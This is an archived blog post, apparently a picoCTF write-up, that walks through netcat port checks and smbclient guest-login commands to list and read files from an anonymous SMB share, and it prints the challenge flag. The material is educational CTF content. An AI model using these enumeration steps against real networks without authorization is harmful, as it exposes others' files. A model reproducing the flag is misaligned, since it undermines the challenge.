# Printer Shares — picoCTF Writeup

- **Source URL:** https://medium.com/@may.hack/printer-shares-picoctf-writeup-181d74ea48b7?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20260503223750/https://medium.com/@may.hack/printer-shares-picoctf-writeup-181d74ea48b7
- **Fetched:** 2026-12-12
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/13468 (id 13468)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# Printer Shares — picoCTF Writeup

## Challenge Description

👉 Given:

`nc -vz mysterious-sea.picoctf.net 52685`
## Understanding the Core Concept

## 🔹 What is SMB?

SMB (Server Message Block) is used for:

- File sharing
- Printer sharing
- Network resource access

👉 In CTFs, “printer” + “shares” = **SMB service**

## 🔹 Key Idea

👉 If a share allows **guest access**, we may directly read files

## Step-by-Step Exploitation (Follow Exactly)

## Step 1 — Check Port

`nc -vz mysterious-sea.picoctf.net 52685`
## Explanation:

- `nc` → netcat
- `-v` → verbose
- `-z` → scan mode

## Output:

`open`
👉 Port is active

## Step 2 — List SMB Shares

`smbclient -L mysterious-sea.picoctf.net -p 52685 -N`
## Explanation:

- `-L` → list shares
- `-p` → port
- `-N` → no password (guest login)

## Output:

👉 Found **public share: shares**

## Step 3 — Connect to Share

`smbclient //mysterious-sea.picoctf.net/shares -p 52685 -N`
## Explanation:

- `//host/share` → access specific share
- `-N` → no password

👉 Opens interactive session

## Step 4 — List Files

`ls`
## Output:

👉 Flag file is directly visible

## Step 5 — Download Files

`get flag.txt`
## Explanation:

- `get` → download file from SMB

## Step 6 — Read Flag

Exit SMB:

`exit`
Then:

`cat flag.txt`
## Output:

`picoCTF{5mb_pr1nter_5h4re5_b3f2f855}`
🎉 **FLAG CAPTURED**

## Why This Works

- SMB share allowed **anonymous access**
- No authentication required
- Sensitive file (`flag.txt`) exposed publicly

👉 Misconfiguration = direct access

## Attack Summary

1. Check open port
2. Identify SMB service
3. List shares
4. Access public share
5. Download flag

## Key Learnings

- SMB shares often allow guest access
- Always check:
- Public shares
- Accessible files
- Misconfigured services can leak sensitive data
- Enumeration is often enough to solve easy challenges

## Final Flag

`picoCTF{5mb_pr1nter_5h4re5_b3f2f855}`
## Conclusion

This challenge highlights a simple but critical issue:

👉 **Exposing files on public network shares can lead to immediate data leakage**

Even without exploitation, misconfiguration alone can compromise security.

## 📬 Stay Connected

If you found this helpful and want to learn more about **web security, hands-on labs**, feel free to follow me for upcoming posts.

✍️ Follow me for more cybersecurity write-ups

🔗 **LinkedIn** — [codermayank](https://www.linkedin.com/in/codermayank/)

📸 **Instagram** — [@mayhack\_](http://instagram.com/mayhack_)

Tags: #BugBounty #EthicalHacking #ChatGPT #CyberSecurity #AIforSecurity #PenetrationTesting #HackerOne #Bugcrowd #WebSecurity #InfoSec
